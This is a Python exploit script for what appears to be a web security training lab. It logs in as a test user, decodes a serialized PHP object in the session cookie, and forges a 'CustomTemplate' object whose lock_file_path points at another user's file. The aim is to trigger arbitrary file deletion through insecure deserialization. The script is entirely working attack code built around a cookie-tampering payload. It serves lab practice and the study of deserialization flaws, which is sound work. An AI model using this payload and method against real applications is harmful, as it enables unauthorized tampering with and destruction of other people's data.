import sys
import time
import base64
import re
import urllib.parse

import requests
import urllib3
from bs4 import BeautifulSoup

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
proxies = {'http': 'http://127.0.0.1:8080', 'https': 'http://127.0.0.1:8080'}


def get_csrf_token(s, url):
    r = s.get(url, verify=False, proxies=proxies, timeout=10)
    soup = BeautifulSoup(r.text, "html.parser")
    tag = soup.find("input", {"name": "csrf"})
    return tag["value"] if tag else None


def login(s, url, username, password):
    csrf = get_csrf_token(s, url + "/login")
    data = {"username": username, "password": password}
    if csrf:
        data["csrf"] = csrf

    r = s.post(url + "/login", data=data, verify=False, proxies=proxies, timeout=10, allow_redirects=True)
    if f"Your username is: {username}" not in r.text:
        print(f"[-] Login failed. Response snippet: {r.text[:300]}")
        return False
    print(f"[+] Logged in as {username}")
    return True


def find_session_cookie(s):
    for name, value in s.cookies.items():
        try:
            decoded = base64.b64decode(urllib.parse.unquote(value))
        except Exception:
            continue
        if decoded.startswith(b"O:"):
            print("[+] Decoded cookie:")
            print(repr(decoded))
            return name, decoded        
    return None, None


def set_tampered_cookie(s):
    payload = 'O:14:"CustomTemplate":1:{s:14:"lock_file_path";s:23:"/home/carlos/morale.txt";}'
    encoded = base64.b64encode(payload.encode()).decode()
    encoded = urllib.parse.quote(encoded, safe="")
    s.cookies.set("session", encoded)
    print("[+] Session cookie updated")


def check_solved(s, url, retries=5, delay=1.5):
    for attempt in range(retries):
        r = s.get(url + "/", verify=False, proxies=proxies, timeout=10)
        if "Congratulations" in r.text:
            print("[+] Lab solved!")
            return True
        if attempt < retries - 1:
            time.sleep(delay)
    print("[-] Lab not solved yet")
    return False


def main():
    if len(sys.argv) != 2:
        print(f"[+] Usage: {sys.argv[0]} <URL>")
        sys.exit(0)

    url = sys.argv[1].strip().rstrip("/")
    s = requests.Session()

    if not login(s, url, "wiener", "peter"):
        return False

    cookie_name, decoded = find_session_cookie(s)
    if cookie_name is None:
        print("[-] Could not find a serialized-object cookie")
        return False
    print(f"[+] Found serialized object in cookie '{cookie_name}'")

    set_tampered_cookie(s)
    print("[+] Tampered cookie set (lock_file_path -> /home/carlos/morale.txt)")

    return check_solved(s, url)


if __name__ == "__main__":
    sys.exit(0 if main() else 1)